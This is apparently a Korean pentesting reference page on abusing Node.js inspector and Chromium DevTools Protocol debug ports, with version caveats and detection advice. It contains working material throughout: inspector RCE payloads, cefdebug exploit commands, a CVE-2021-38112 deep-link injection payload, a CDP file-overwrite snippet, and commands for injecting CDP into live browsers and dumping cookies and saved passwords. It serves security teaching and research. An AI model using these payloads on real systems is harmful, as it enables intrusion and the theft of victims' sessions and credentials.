# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Node inspector/CEF 디버그 악용

{{#include ../../banners/hacktricks-training.md}}

과거의 실제 사례로는 Multimaster 실습과 CVE-2019-1414 Visual Studio Code 디버거 공격이 있습니다. 모든 최신 Electron 또는 Chromium 대상이 동일한 기능을 노출한다고 가정하지 말고, 특정 버전에 해당하는 사례로 참고하세요.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

[문서에 따르면](https://nodejs.org/learn/getting-started/debugging): `--inspect` 스위치로 시작한 Node.js 프로세스는 디버깅 클라이언트의 연결을 기다립니다. **기본적으로** 호스트와 포트 **`127.0.0.1:9229`** 에서 연결을 기다립니다. 각 프로세스에는 **고유한** **UUID**도 할당됩니다.<sup>[[4]](#references)</sup>

Inspector 클라이언트가 연결하려면 호스트 주소, 포트, UUID를 알고 지정해야 합니다. 전체 URL은 `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`와 같은 형태입니다.<sup>[[4]](#references)</sup>

> [!WARNING]
> **디버거는 Node.js 실행 환경에 대한 전체 접근 권한을 가지므로**, 이 포트에 연결할 수 있는 악의적인 행위자는 Node.js 프로세스의 권한으로 임의 코드를 실행할 수 있습니다(**잠재적인 권한 상승**).<sup>[[4]](#references)</sup>

Inspector를 시작하는 방법에는 여러 가지가 있습니다.<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

검사 중인 프로세스를 시작하면 다음과 같은 내용이 표시됩니다:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

**CEF**(**Chromium Embedded Framework**) 기반 프로세스는 `--remote-debugging-port=9222`를 사용해 디버거를 노출할 수 있습니다. 이는 Node.js 인스펙터가 아니라 [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/)을 통해 브라우저를 노출하므로, Node.js `process` 기반 페이로드는 기본적으로 직접 적용할 수 없습니다.<sup>[[2]](#references)[[5]](#references)</sup>

디버깅이 활성화된 브라우저를 시작하면 다음과 비슷한 내용이 나타납니다.<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>CDP 엔드포인트 열거 및 제어

HTTP 탐색 엔드포인트는 **브라우저** WebSocket과 개별 **대상**(탭, 워커, 확장 프로그램 등) WebSocket을 구분합니다. 브라우저 엔드포인트는 `/json/version`으로, 대상은 `/json/list`로 조회합니다. 반환된 `webSocketDebuggerUrl` 값은 CDP의 JSON-RPC 유사 메시지를 사용해 직접 제어할 수 있습니다.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

예를 들어 `websocat "$BROWSER_WS"`로 연결한 다음 `{"id":1,"method":"Target.getTargets"}` 또는 `{"id":2,"method":"Storage.getCookies"}`를 전송합니다. 페이지 타깃(`websocat "$PAGE_WS"`)에서는 `Runtime.evaluate`가 해당 렌더러에서 실행되고 `Page.captureScreenshot`이 base64로 인코딩된 스크린샷을 반환합니다. `document.cookie`로는 `HttpOnly` 쿠키를 확인할 수 없지만, `Storage.getCookies`는 브라우저에 쿠키 저장소의 내용을 요청합니다.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### <span class="translation-source-anchor" id="브라우저-websockets-및-same-origin-policy"></span>브라우저, WebSocket 및 동일 출처 정책 <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

웹 브라우저에서 열린 웹사이트는 브라우저 보안 모델에 따라 WebSocket 및 HTTP 요청을 보낼 수 있습니다. **고유한 디버거 세션 ID를 얻으려면** **초기 HTTP 연결**이 필요합니다. **동일 출처 정책**은 웹사이트가 **이 HTTP 연결을 생성하지 못하도록** **막습니다**. [**DNS 리바인딩 공격**](https://en.wikipedia.org/wiki/DNS_rebinding)**에 대한** 추가 보안 조치로, Node.js는 연결의 **'Host' 헤더**가 **IP 주소** 또는 정확히 **`localhost`** 를 지정하는지 확인합니다.<sup>[[4]](#references)</sup>

> [!TIP]
> 이 **보안 조치는 inspector를 악용해** **HTTP 요청을 보내는 것만으로** 코드를 실행하는 일을 방지합니다(SSRF 취약점을 악용하면 이렇게 할 수 있습니다).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>실행 중인 프로세스에서 inspector 시작하기

실행 중인 nodejs 프로세스에 **SIGUSR1 신호**를 보내면 기본 포트에서 **inspector가 시작**됩니다. 다만 이를 위해서는 충분한 권한이 필요하므로, **프로세스 내부 정보에 대한 특권적 접근**이 가능해질 수는 있지만 직접적인 권한 상승으로 이어지지는 않습니다.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> 컨테이너에서는 프로세스가 종료되면 **컨테이너**도 함께 **종료되므로**, `--inspect`를 사용하기 위해 **프로세스를 종료하고 새 프로세스를 시작하는 것**은 **선택할 수 없는 방법**입니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="inspectordebugger에-연결"></span><span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>인스펙터/디버거에 연결

**Chromium 기반 브라우저**에 연결하려면 Chrome 또는 Edge에서 각각 `chrome://inspect` 또는 `edge://inspect` URL에 접속할 수 있습니다. Configure 버튼을 클릭한 뒤 **대상 호스트와 포트**가 올바르게 목록에 있는지 확인해야 합니다. 다음 이미지는 원격 코드 실행(RCE) 예시를 보여줍니다.<sup>[[2]](#references)[[4]](#references)</sup>

![이후 디버거에 접속할 수 있는 URL이 나타납니다. 예: ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - 인스펙터/디버거에 연결: Chromium 기반 브라우저에 연결하려면, ...](<../../images/image (674).png>)

**명령줄**을 사용하면 다음과 같이 디버거/인스펙터에 연결할 수 있습니다.<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

[**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) 도구를 사용하면 로컬에서 실행 중인 **인스펙터를 찾고** 여기에 **코드를 주입할** 수 있습니다.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/)을 통해 브라우저에 연결한 경우에는 **NodeJS RCE 익스플로잇이 작동하지 않는다**는 점에 유의하세요(이 프로토콜로 할 수 있는 흥미로운 작업을 찾으려면 API를 확인해야 합니다).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="nodejs-debuggerinspector의-rce"></span><span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>NodeJS Debugger/Inspector에서의 RCE

> [!TIP]
> Electron에서 XSS를 통한 RCE를 얻는 방법을 찾고 있다면 [**Electron에서 XSS를 통한 RCE에 관한 이 페이지를 확인하세요.**](../../desktop-application-security/electron-desktop-apps/index.html)

Node **inspector**에 **연결**할 수 있을 때 **RCE**를 얻는 일반적인 방법으로는 다음과 같은 것을 사용하는 방법이 있습니다(이는 **Chrome DevTools Protocol에 연결한 경우에는 작동하지 않는 것으로 보입니다**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Chrome DevTools Protocol 페이로드

API는 여기에서 확인할 수 있습니다: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
이 섹션에서는 사람들이 이 프로토콜을 악용하는 데 사용한 흥미로운 방법들을 나열하겠습니다.

### <span class="translation-source-anchor" id="chrome-136-기본-프로필-제한"></span><span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Chrome 136+의 기본 프로필 제한

**Chrome 136**부터 Chrome은 `--remote-debugging-port`와 `--remote-debugging-pipe`가 **기본 Chrome 데이터 디렉터리**를 대상으로 할 때 이를 무시합니다. 이 옵션은 표준 경로가 아닌 `--user-data-dir`과 함께 사용해야 합니다. 이 디렉터리의 별도 암호화 키와 격리된 브라우저 상태 덕분에 단순히 플래그를 사용하는 기법으로는 사용자의 일반적인 인증된 프로필에 접근할 수 없습니다. 검증 없이 이 Chrome 전용 제한이 이전 Chrome 빌드, Chrome for Testing, Electron/CEF 애플리케이션 또는 다른 Chromium 파생 제품에도 적용된다고 가정해서는 안 됩니다.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

따라서 현재 Chrome 프로세스가 `--remote-debugging-port`만으로 실행된 것을 확인했다고 해서 CDP가 활성화되었다는 **증거가 되지는 않습니다**. 리스너와 `/json/version`을 확인하고, 실제로 어떤 프로필이 이를 뒷받침하는지 파악해야 합니다.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="deep-link를-통한-parameter-injection"></span><span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>딥 링크를 통한 매개변수 주입

[**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)에서 Rhino Security는 CEF 기반 애플리케이션이 시스템에 **사용자 지정 URI를 등록**했으며(workspaces://index.html), 이 URI가 전체 URI를 전달받아 URI에서 일부가 구성된 설정으로 **CEF 기반 애플리케이션을 실행**한다는 사실을 발견했습니다.<sup>[[8]](#references)</sup>

URI 매개변수가 URL 디코딩된 뒤 기본 CEF 애플리케이션을 실행하는 데 사용된다는 사실이 밝혀졌습니다. 이를 통해 사용자는 **명령줄**에 **`--gpu-launcher`** 플래그를 **주입**하여 임의의 명령을 실행할 수 있었습니다.<sup>[[8]](#references)</sup>

따라서 다음과 같은 페이로드를 사용할 수 있습니다:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

calc.exe를 실행합니다.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>파일 덮어쓰기

**다운로드한 파일이 저장될** 폴더를 변경하고 파일을 다운로드하여, 애플리케이션에서 자주 사용되는 **소스 코드**를 **악성 코드**로 **덮어씁니다**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-및-exfiltration"></span><span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>WebDriver RCE 및 정보 유출

STAR Labs는 노출된 WebDriver/CDP 서비스가 임의 파일 읽기와 RCE를 가능하게 할 수 있으며, 일부 구성에서는 DNS 리바인딩으로 익스플로잇 체인을 완성할 수 있음을 보여주었습니다.<sup>[[9]](#references)</sup>

ChromeDriver의 WebDriver 서비스는 Chrome DevTools/CDP와 별개입니다. [`goog:chromeOptions.binary` 기능](https://developer.chrome.com/docs/chromedriver/capabilities)은 새 세션을 위해 실행할 브라우저 실행 파일을 선택합니다. 권한이 없는 호출자가 root로 실행 중인 ChromeDriver 서비스에 접근해 자신이 제어하는 실행 파일 경로를 지정한 세션을 제출할 수 있다면, 그 실행 과정에서 서비스의 권한 경계를 넘을 수 있습니다. `/sessions` 응답이 비어 있어도 새 세션을 만들 수 없는지는 확정되지 않습니다. 이 경로를 사용할 수 있다고 결론 내리기 전에 프로세스 소유자, 리스너의 실제 접근 가능 여부, 세션 인가, 실행 파일 접근 권한, 격리 상태를 확인해야 합니다. 프로세스 이름이나 통상적인 포트만으로는 충분하지 않습니다. [Google의 보안 지침](https://developer.chrome.com/docs/chromedriver/security-considerations)은 권한이 없는 계정으로 ChromeDriver를 실행하도록 권고합니다. 수동적인 열거 과정에서 WebDriver 세션을 만들어서는 안 됩니다.

이전의 브라우저 자동화 및 Chromium 보안 사례를 더 살펴보려면 Counter WebDriver 분석 글과 Project Zero 이슈 773, 1742, 1944를 참고하세요.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="실행-중인-chromium-프로세스에서-cdp-활성화하기"></span><span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>실행 중인 Chromium 프로세스에서 CDP 활성화

Chrome의 기본 프로필 제한은 명령줄을 통한 활성화 경로만 차단합니다. 동일 사용자 권한으로 브라우저 프로세스를 조작할 수 있다면, 원본 [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler)와 Cobalt Strike [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF)는 이미 실행 중인 `chrome.exe` 또는 `msedge.exe` 내부에서 Chromium의 내보내지 않은 `content::DevToolsAgentHost::StartRemoteDebuggingServer`를 호출합니다. 따라서 엔드포인트는 실제 프로필에 속하며 해당 프로필의 탭, 확장 프로그램, 쿠키, 인증된 상태를 유지합니다.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

일반적인 x64 Chrome/Edge 프로세스에서 BOF는 브라우저 창과 로드된 `chrome.dll`/`msedge.dll`을 찾고, 원격 PE에서 마스킹된 시그니처를 스캔하며, 스텁과 컨텍스트 블록을 할당하고, 창 프로시저를 일시적으로 교체한 뒤 브라우저 **UI 스레드**에서 최종 호출을 실행합니다. 필요한 런타임 요소는 `StartRemoteDebuggingServer`, Chromium의 `operator new`, `TCPServerSocketFactory::CreateForHttpServer`, 팩터리 vtable입니다. 필수 시그니처 중 하나라도 일치하는 항목이 정확히 하나가 아니면 실행이 중단됩니다.<sup>[[15]](#references)[[16]](#references)</sup>

BOF는 브라우저 모드와 선택적 포트를 인수로 받습니다. 그런 다음 보조 스크립트로 엔드포인트를 확인하고 쿠키를 수집할 수 있습니다. `chrome-iso`는 Chrome의 Windows Process Isolation 경계를 위한 별도의 경로입니다.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

`chrome-iso` 경로는 격리된 프로세스에 대해 조회 권한으로 제한된 핸들만 사용합니다. 실행 중인 프로세스의 PE 이미지 크기와 일치하는 설치된 `chrome.dll`을 식별하고, 해당 로컬 이미지에서 심볼을 확인한 다음, Chromium의 `WindowImpl` 디스패치와 동기식 `WM_COPYDATA`, 기존 이미지의 User32 훅을 사용해 UI 스레드에 접근합니다.<sup>[[16]](#references)</sup>

> [!WARNING]
> 이는 인증 없이 네트워크를 우회하는 기법이 아니라 **침해 후 브라우저 프로세스 조작** 기법입니다. 관련 C++ 심볼은 내보내지지 않으며 브라우저 업데이트 후 변경될 수 있으므로 빌드에 따라 적용 가능 여부가 달라집니다.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="브라우저-업데이트-후-signature-갱신하기"></span><span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>브라우저 업데이트 후 시그니처 갱신

대상에 설치된 `chrome.dll` 또는 `msedge.dll`의 정확한 버전과 그에 일치하는 PDB를 사용합니다. Windows SDK의 `symchk.exe`가 심볼을 다운로드하면, 저장소의 스크립트가 `StartRemoteDebuggingServer`를 찾고 할당자/소켓 팩토리 입력값을 도출하거나 BOF에 포함된 모든 시그니처를 검증합니다.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

검색 결과가 0건이거나 여러 건일 때 임의의 주소로 대체해서는 안 됩니다. 알려진 `operator new` 또는 `CreateForHttpServer` 패턴이 너무 많이 바뀌어 새 마스크의 출발점으로 사용할 수 없다면, PDB와 함께 `pe_signature_finder.py`를 사용해 해당 심볼을 살펴보고 대상 모듈에서 고유한 바이트 시퀀스를 도출하세요.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="cdp-toolkit을-사용한-인증된-브라우저-추출"></span><span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>CDP Toolkit을 이용한 인증된 브라우저에서의 추출

이 기법은 App-Bound Encryption (ABE)을 오프라인에서 복호화하거나 기기 바인딩을 제거하지 않습니다. 대신 정상적인 브라우저를 **복호화 오라클이자 인증된 상호작용 프록시**로 활용합니다. `Storage.getCookies`는 실행 중인 브라우저에 쿠키 저장소의 내용을 요청하고, 탐색 및 스크린캐스트 워크플로는 요청, 저장소, 기업 인증, 기기 바인딩 동작이 피해자의 기존 브라우저 내에서 이루어지도록 합니다.<sup>[[17]](#references)[[18]](#references)</sup>

루프백 CDP 리스너를 공격자의 피벗을 통해 라우팅한 후, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit)을 사용해 일반적인 아티팩트를 열거하고 수집할 수 있습니다.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump`, `tabs screenshot`는 대부분 `/json/version`, 대상 목록, `Storage.getCookies`, `Page.captureScreenshot`을 감싼 래퍼입니다. 반면 방문 기록, 북마크, 확장 프로그램, 비밀번호 메타데이터를 가져오려면 임시 `chrome://`/`edge://` WebUI 대상이 필요합니다. 툴킷은 해당 화면이 렌더링될 때까지 기다린 다음 모델이나 DOM을 살펴보고, 결과를 수집한 뒤 대상을 닫습니다.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump`는 한 단계 더 나아갑니다. 실제로 저장된 로그인 정보의 origin을 열고, 자격 증명 입력 필드에 포커스를 맞춘 뒤, CDP 입력 이벤트로 브라우저의 기본 자동 완성 제안을 선택하고 채워진 값을 읽습니다. origin/port/path는 저장된 비밀번호의 realm과 거의 정확히 일치해야 합니다. 제안 팝업은 브라우저의 네이티브 UI이므로 표시 모드가 안정적인 기본 선택입니다.<sup>[[17]](#references)[[18]](#references)</sup>

실시간 상호작용의 경우 `browser-takeover screencast`는 프레임을 스트리밍하고 실제 대상에 입력을 전달합니다(백그라운드 또는 화면 밖 모드 포함). 반면 `browser-takeover proxy`는 로컬에서 HTTP 및 HTTPS `CONNECT`를 받아 숨겨진 Chrome 대상을 통해 업스트림 요청을 수행하며, 숨겨진 대상을 사용할 수 없으면 백그라운드 탭으로 전환합니다. 이 방식은 피해자의 네트워크/인증 컨텍스트를 유지하지만, 반환된 콘텐츠를 운영자의 브라우저가 렌더링하므로 복잡한 클라이언트 측 애플리케이션에서는 원래 동작을 재현하는 정확도가 떨어집니다.<sup>[[17]](#references)[[18]](#references)</sup>

탐지 시에는 `--remote-debugging-*` 명령줄 텔레메트리에만 의존하지 마세요. 브라우저 프로세스에 대한 비정상적인 핸들 및 메모리 작업(`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, 스레드 생성), DLL 주입, Chrome/Edge가 소유한 예상치 못한 루프백 수신 소켓도 연관 지어 분석해야 합니다.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>침해 후 활동

실제 환경에서 Chromium 기반 브라우저를 사용하는 사용자 PC를 **침해한 후**, 과거에 사용되던 기법 중 하나는 디버깅을 활성화해 브라우저를 다시 실행하고 루프백 포트를 포워딩하는 것이었습니다. 선택한 프로필을 여전히 허용하는 제품/빌드에서는 이 방법으로 피해자의 브라우징 상태가 노출될 수 있지만, Chrome 136+는 기본 데이터 디렉터리에 대해 이를 허용하지 않습니다.<sup>[[7]](#references)[[14]](#references)</sup>

이전 버전 또는 특정 버전의 대상을 위해 원래의 재실행 명령을 아래에 그대로 남겨 두었습니다. 두 번째 명령은 현재 Chrome에서 지원하는 방식이지만, 피해자가 평소 사용하던 인증된 상태를 다시 여는 대신 격리된 프로필을 생성합니다.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

macOS에서 Chromium을 다시 실행하거나 확장 프로그램 및 CDP를 활용하는 기법은 [macOS Chromium 인젝션](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md)을 참조하세요.



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - CEF/Chromium 디버거 검사 및 익스플로잇 도구](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Chrome DevTools 디버거를 통한 Visual Studio Code 원격 코드 실행](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.js 디버깅 가이드 - 시작하기](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome DevTools 프로토콜](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 풀이 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [익스플로잇 이후: Chrome의 디버깅 기능을 악용하여 브라우징 세션을 원격으로 관찰하고 제어하기](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: AWS WorkSpaces 원격 코드 실행](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [나한테 말하는 거야? - DNS 리바인딩과 CDP를 통한 WebDriver RCE (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Webdriver 대응 - 봇에서 RCE까지](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero 이슈 773 (Chromium 버그 트래커)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero 이슈 1742 (Chromium 버그 트래커)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero 이슈 1944 (Chromium 버그 트래커)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [보안 개선을 위한 원격 디버깅 스위치 변경 사항 - Chrome for Developers](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [실행 중인 Edge 브라우저에 CDP 주입하기: 런타임 브라우저 계측 심층 분석](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - 쿠키 몬스터의 귀환](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
